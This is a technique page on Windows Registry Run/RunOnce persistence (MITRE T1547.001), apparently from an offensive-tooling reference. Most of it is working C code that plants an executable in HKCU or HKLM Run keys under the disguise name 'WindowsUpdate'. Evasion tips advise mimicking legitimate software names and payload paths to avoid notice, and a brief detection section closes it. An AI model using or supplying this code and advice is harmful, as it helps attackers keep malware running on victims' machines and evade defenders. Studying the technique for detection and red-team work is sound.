# Registry Run / RunOnce Persistence

## Overview

Write an executable path into a registry Run or RunOnce key so it executes automatically on user logon or system startup.

- **MITRE ATT&CK**: T1547.001
- **Privilege**: HKCU (standard user) or HKLM (administrator)
- **Trigger**: User logon
- **Stealth**: Low — well-known and frequently monitored

## Registry Paths

| Key | Root | Behavior |
|-----|------|----------|
| `Software\Microsoft\Windows\CurrentVersion\Run` | HKCU | Runs every logon (current user) |
| `Software\Microsoft\Windows\CurrentVersion\Run` | HKLM | Runs every logon (all users, admin required) |
| `Software\Microsoft\Windows\CurrentVersion\RunOnce` | HKCU | Runs once on next logon, then deleted |
| `Software\Microsoft\Windows\CurrentVersion\RunOnce` | HKLM | Runs once on next logon, all users |

## Complete C Implementation

```c
#include <Windows.h>
#include <strsafe.h>
#include <shlwapi.h>
#include <stdio.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Advapi32.lib")

#define VALUE_NAME      L"WindowsUpdate"    // Registry value name (customize to blend in)
#define MAX_CMD_LEN     2048

static BOOL IsProcessElevated(void) {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION Elevation = { 0 };
    DWORD dwReturnLength = 0;
    BOOL bElevated = FALSE;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) goto _END;
    GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(TOKEN_ELEVATION), &dwReturnLength);
    bElevated = Elevation.TokenIsElevated;
_END:
    if (hToken) CloseHandle(hToken);
    return bElevated;
}

static BOOL SetRegistryRunValue(
    IN HKEY     hRootKey,
    IN LPCWSTR  pszSubKey,
    IN LPCWSTR  pszValueName,
    IN LPCWSTR  pszBinaryPath,
    IN LPCWSTR  pszArgs         // Optional, may be NULL
) {
    HKEY    hKey            = NULL;
    DWORD   dwDisposition   = 0;
    DWORD   dwDataLength    = 0;
    LSTATUS STATUS          = ERROR_SUCCESS;
    WCHAR   szCmdLine[MAX_CMD_LEN] = { 0 };

    // Build command line: "C:\path\to\binary.exe" [args]
    if (pszArgs && lstrlenW(pszArgs) > 0)
        StringCchPrintfW(szCmdLine, MAX_CMD_LEN, L"\"%s\" %s", pszBinaryPath, pszArgs);
    else
        StringCchPrintfW(szCmdLine, MAX_CMD_LEN, L"\"%s\"", pszBinaryPath);

    dwDataLength = (lstrlenW(szCmdLine) + 1) * sizeof(WCHAR);

    if ((STATUS = RegCreateKeyExW(hRootKey, pszSubKey, 0, NULL,
            REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL,
            &hKey, &dwDisposition)) != ERROR_SUCCESS) {
        printf("[!] RegCreateKeyExW Failed: 0x%08X\n", STATUS);
        goto _END_OF_FUNC;
    }

    if ((STATUS = RegSetValueExW(hKey, pszValueName, 0, REG_SZ,
            (PBYTE)szCmdLine, dwDataLength)) != ERROR_SUCCESS) {
        printf("[!] RegSetValueExW Failed: 0x%08X\n", STATUS);
    }

_END_OF_FUNC:
    if (hKey) RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}

// Example usage:
// SetRegistryRunValue(HKEY_CURRENT_USER,
//     L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
//     VALUE_NAME, L"C:\\Users\\Public\\agent.exe", L"--silent");
```

## Privilege Logic

```c
// HKCU — no elevation required
SetRegistryRunValue(HKEY_CURRENT_USER,
    L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    VALUE_NAME, pszBinaryPath, pszArgs);

// HKLM — admin required, check first
if (!IsProcessElevated()) {
    printf("[!] HKLM requires Administrator privileges\n");
    return -1;
}
SetRegistryRunValue(HKEY_LOCAL_MACHINE,
    L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    VALUE_NAME, pszBinaryPath, pszArgs);
```

## Cleanup

```powershell
# Remove HKCU Run key
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdate" -Force

# Remove HKLM Run key (admin)
Remove-ItemProperty -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdate" -Force

# Via cmd
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /f
reg delete "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /f
```

## Evasion Tips

- Use value names that blend in with legitimate software (e.g., `OneDriveSetup`, `SecurityHealth`)
- Place the payload binary in a legitimate-looking path: `C:\Users\Public\Libraries\`, `C:\ProgramData\Microsoft\`
- For RunOnce: the key is auto-deleted after execution — lower forensic footprint
- HKCU Run keys don't require admin and are less monitored in some environments

## Detection Notes

- Sysmon Event ID 13: Registry value set
- Autoruns.exe by Sysinternals enumerates all Run/RunOnce keys
- EDRs commonly alert on new values in Run keys
